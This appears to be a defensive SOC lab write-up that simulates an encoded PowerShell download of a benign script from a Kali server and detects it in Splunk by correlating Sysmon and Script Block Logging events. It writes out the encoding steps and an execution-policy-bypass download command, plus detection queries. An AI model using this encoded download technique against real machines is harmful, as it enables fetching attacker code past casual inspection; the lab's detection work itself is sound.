# Scenario 2: Detecting an Encoded PowerShell Download

## Summary

This lab simulated **assumed initial access**: an operator manually ran a command in the Windows VM to represent code execution already available on an endpoint. A child `powershell.exe` process used `-EncodedCommand` to download a **benign** PowerShell file from a Kali HTTP server into `%TEMP%`. The downloaded script only prints a lab message and **was not executed**. The investigation correlated Sysmon process creation (Event ID 1), file creation (Event ID 11), and network connection (Event ID 3) by `ProcessGuid`, then used PowerShell Script Block Logging (Event ID 4104) to read the decoded command.

This demonstrates [T1059.001 - PowerShell](https://attack.mitre.org/techniques/T1059/001/), [T1027.010 - Command Obfuscation](https://attack.mitre.org/techniques/T1027/010/), and a benign simulation of [T1105 - Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/). The analytical step beyond Scenario 1 is **correlation across telemetry sources**, rather than counting a burst of events.

![Encoded PowerShell process and its ProcessGuid](screenshots/02-04-encoded-process.png)

## Lab and telemetry

| Component | Role |
|---|---|
| Kali `192.168.233.128` | Served the benign `update.ps1` over HTTP on port `8080` and generated the UTF-16LE Base64 command. |
| Windows `DESKTOP-EIH0DSP` (`192.168.233.131` in the HTTP log) | Simulated the already-accessible endpoint and generated Sysmon and PowerShell logs. |
| Ubuntu `192.168.233.130` | Hosted Splunk Enterprise; the Windows Universal Forwarder sent events to port `9997`. |
| Splunk `index=main` | Held Windows event data. Sysmon and PowerShell used `XmlWinEventLog`, so searches selected the specific channel with `source`. |

PowerShell Script Block Logging was enabled on the Windows VM. The Windows Universal Forwarder monitored `Microsoft-Windows-PowerShell/Operational` in addition to the Sysmon channel. The relevant input was:

**[VM Windows - Admin]** `C:\Program Files\SplunkUniversalForwarder\etc\system\local\inputs.conf`

```ini
[WinEventLog://Microsoft-Windows-PowerShell/Operational]
disabled = 0
renderXml = true
```

No `index =` override was set, so the events used `index=main`. The Script Block Logging check was performed in a newly opened PowerShell session because an older session may retain the previous policy state.

## Controlled simulation

**[Kali]** A one-line, harmless script was served from `~/payloads`:

```bash
echo 'Write-Output "SOC lab benign payload - scenario 2"' > update.ps1
python3 -m http.server 8080
```

![Benign payload and HTTP server](screenshots/02-01-payload-server.png)

**[Kali]** The download command was encoded outside the Windows VM. PowerShell's `-EncodedCommand` expects Base64 of UTF-16LE text, not UTF-8. The Bash single quotes kept `$env:TEMP` literal until PowerShell evaluated it on Windows:

```bash
CMD='Invoke-WebRequest -UseBasicParsing -Uri "http://192.168.233.128:8080/update.ps1" -OutFile "$env:TEMP\update.ps1"'
printf '%s' "$CMD" | iconv -t UTF-16LE | base64 -w0; echo
```

**[VM Windows - biasa]** A fresh PowerShell window ran `powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand <BASE64_FROM_KALI>`. The lab omitted `-WindowStyle Hidden` to keep the interactive console visible. The HTTP server logged a `GET /update.ps1` request with status `200` from `192.168.233.131`.

![Kali HTTP server received the Windows download](screenshots/02-02-http-get.png)

**[VM Windows - biasa]** `Test-Path "$env:TEMP\update.ps1"` returned `True`, and `Get-Content "$env:TEMP\update.ps1"` displayed the one-line benign payload. The script was not run.

![Downloaded file exists and contains the benign payload](screenshots/02-03-windows-downloaded-file.png)

## Detection and investigation

### D1 - Identify the encoded child process

**[Browser host]** A Sysmon Event ID 1 search found one process with `-EncodedCommand`. Its parent and child were both `powershell.exe`, consistent with the manual simulation. The child's `ProcessGuid` was `{078c9744-1a00-6b0d-d805-000000000600}`. This GUID is stronger than a shared destination IP for tying later Sysmon events to the specific process.

The reusable hunt starts with:

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
(Image="*\\powershell.exe" OR Image="*\\pwsh.exe")
(CommandLine="*-enc*" OR CommandLine="*-EncodedCommand*" OR CommandLine="* -e *" OR CommandLine="* -ec *")
| sort - _time
| table _time, host, User, ParentImage, Image, CommandLine, ProcessGuid
```

The screenshot uses a compact presentation query that extracts the flag and Base64 prefix so the parent, child, and GUID fit on one screen. The full command line remains available in the raw event.

![Sysmon Event ID 1: encoded child process](screenshots/02-04-encoded-process.png)

### D2 - Recover the encoded command

**[Browser host]** `rex` extracted the Base64 value from Sysmon's `CommandLine`. The value began `SQBuAHYA...`, matching the command used in the simulation:

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 CommandLine="*-EncodedCommand*"
| rex field=CommandLine "(?i)-(e|ec|enc|encodedcommand)\s+(?<b64>[A-Za-z0-9+/=]{20,})"
| table _time, b64
```

**[Kali]** The Base64 was decoded as UTF-16LE. Decoding the bytes as ordinary UTF-8 would produce null characters between letters.

```bash
printf '%s' "$B64" | base64 -d | iconv -f UTF-16LE -t UTF-8; echo
```

The result was `Invoke-WebRequest -UseBasicParsing -Uri "http://192.168.233.128:8080/update.ps1" -OutFile "$env:TEMP\update.ps1"`.

![Decoded command in Kali](screenshots/02-05-decoded-command.png)

### D3 - Read the decoded Script Block Logging event

**[Browser host]** PowerShell Event ID 4104 recorded the readable `Invoke-WebRequest` script block at `2026-11-30 06:38:58.897` in the Splunk UI. This explains why Base64 on the process command line did not hide the content from Script Block Logging.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-PowerShell/Operational" EventCode=4104
ScriptBlockText="*Invoke-WebRequest*"
| sort - _time
| table _time, host, ScriptBlockText
```

![PowerShell Event ID 4104 exposes the readable command](screenshots/02-06-script-block-4104.png)

Event ID 4104 does not automatically carry Sysmon's `ProcessGuid`. Here it supports the same activity through the host, close timestamp, URL, and output path; it is not represented as a GUID join.

### D4 - Match the network connection

**[Browser host]** Sysmon Event ID 3 showed `192.168.233.128:8080` at `06:39:00.943` with the same `ProcessGuid` as D1. Another connection to that destination appeared earlier at `06:33:50.648`, but its GUID differed. A destination-only filter would group these two separate processes together.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=3 Image="*\\powershell.exe"
| sort - _time
| table _time, host, Image, DestinationIp, DestinationPort, ProcessGuid
```

![Network connection matched by ProcessGuid](screenshots/02-07-network-connection.png)

### D5 - Distinguish payload file creation from PowerShell housekeeping

**[Browser host]** Sysmon Event ID 11 recorded two files with the child process's GUID. The first, `__PSScriptPolicyTest_*.ps1` at `06:38:58.803`, is a PowerShell temporary file used in application-control policy detection, not the downloaded payload. [Microsoft documents this filename pattern](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control?view=powershell-7.5). The second, `%TEMP%\update.ps1` at `06:38:59.025`, is the simulation's file.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=11
ProcessGuid="{078c9744-1a00-6b0d-d805-000000000600}"
| sort _time
| table _time, host, Image, TargetFilename, ProcessGuid
```

![Sysmon file creations: policy test and downloaded file](screenshots/02-08-file-create.png)

### D6 - Build a process-specific Sysmon timeline

**[Browser host]** Filtering Event IDs 1, 3, and 11 by the same GUID yielded four rows. The `Detail` field chose the useful attribute for each event type and kept the table readable:

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode IN (1,3,11)
ProcessGuid="{078c9744-1a00-6b0d-d805-000000000600}"
| eval Detail=case(EventCode=1,"Encoded PowerShell process",EventCode=3,"Connection to ".DestinationIp.":".DestinationPort,EventCode=11,TargetFilename)
| sort _time
| table _time, EventCode, Detail, ProcessGuid
```

![Sysmon timeline for the encoded child process](screenshots/02-09-process-timeline.png)

## Findings

Times below are **as displayed by Splunk** for endpoint events. The Kali HTTP server showed a different local clock time (`01:38:59`), so its printed time is not used to order the Windows events without a timezone check.

| Splunk `_time` on 2026-11-30 | Source | Observation |
|---|---|---|
| `06:38:58.736` | Sysmon 1 | Child `powershell.exe` started with `-EncodedCommand`; GUID `{078c9744-1a00-6b0d-d805-000000000600}`. |
| `06:38:58.803` | Sysmon 11 | PowerShell created a temporary `__PSScriptPolicyTest_*.ps1` file. |
| `06:38:58.897` | PowerShell 4104 | Decoded `Invoke-WebRequest` targeted `192.168.233.128:8080/update.ps1` and `%TEMP%\update.ps1`. |
| `06:38:59.025` | Sysmon 11 | `%TEMP%\update.ps1` was created. |
| `06:39:00.943` | Sysmon 3 | The same Sysmon process GUID had a connection event to `192.168.233.128:8080`. |

The **recorded** Sysmon ordering was process → policy-test file → `update.ps1` file → network event. This is an observation about event timestamps, not a claim that network transfer occurred after the download completed. The Kali `GET 200` and Windows `Get-Content` provide the separate evidence that the file was transferred and saved.

## Detection rule and triage

The D1 SPL above is a **hunt and alert candidate** for encoded PowerShell execution. It was validated against this simulation, not against production traffic. An analyst should pivot from the process event to its `ProcessGuid`, inspect Event IDs 3 and 11, and read PowerShell 4104 for the decoded intent. In this case, that sequence established an outbound HTTP download into TEMP even though only one encoded process event occurred.

Possible benign causes include administration scripts, endpoint management systems such as SCCM or Intune, and installers that use encoded PowerShell. Tune using known parent processes, users, approved script paths, and destination allowlists. Do not equate every 4104 TEMP path with a threat: Windows SDIAG scripts and `__PSScriptPolicyTest_*` files are examples of contextual noise. Simple `prompt` and `$Host` script blocks are also poor alert triggers.

## Limits and lessons learned

- The payload was benign and was only downloaded. This test did not demonstrate execution of `update.ps1`, malware behavior, or AV/EDR evasion.
- The simulation assumed code execution on the Windows endpoint; it did not demonstrate phishing or an initial-access exploit.
- Only one Windows endpoint and a small NAT lab were examined. The queries require tuning before use as production alerts.
- FileCreate coverage depends on the Sysmon configuration. This run did record `update.ps1`, but other extensions or paths may be filtered.
- A prior Windows VM suspend caused the Universal Forwarder to stall. A fresh health check after boot was necessary. `_time` is endpoint event time; `_indextime` is Splunk ingestion time and may differ when the forwarder sends backlog.
- PowerShell Script Block Logging should be tested in a newly opened PowerShell session after the policy is enabled.

## Screenshot checklist

All nine screenshots below were captured during this run and are included in `screenshots/` beside this writeup.

| File | Evidence |
|---|---|
| `02-01-payload-server.png` | Benign payload and Kali HTTP server on port 8080. |
| `02-02-http-get.png` | HTTP `GET /update.ps1`, status 200, from Windows `.131`. |
| `02-03-windows-downloaded-file.png` | `Test-Path` returned `True`; file content matches the benign payload. |
| `02-04-encoded-process.png` | Sysmon 1: parent, child, encoded flag, and GUID. |
| `02-05-decoded-command.png` | UTF-16LE Base64 decode revealed the download command. |
| `02-06-script-block-4104.png` | PowerShell 4104 recorded the readable script block. |
| `02-07-network-connection.png` | Sysmon 3: destination IP, port, and matching GUID. |
| `02-08-file-create.png` | Sysmon 11: policy-test file and `update.ps1` with matching GUID. |
| `02-09-process-timeline.png` | Ordered Sysmon 1, 11, 11, and 3 events for the same GUID. |

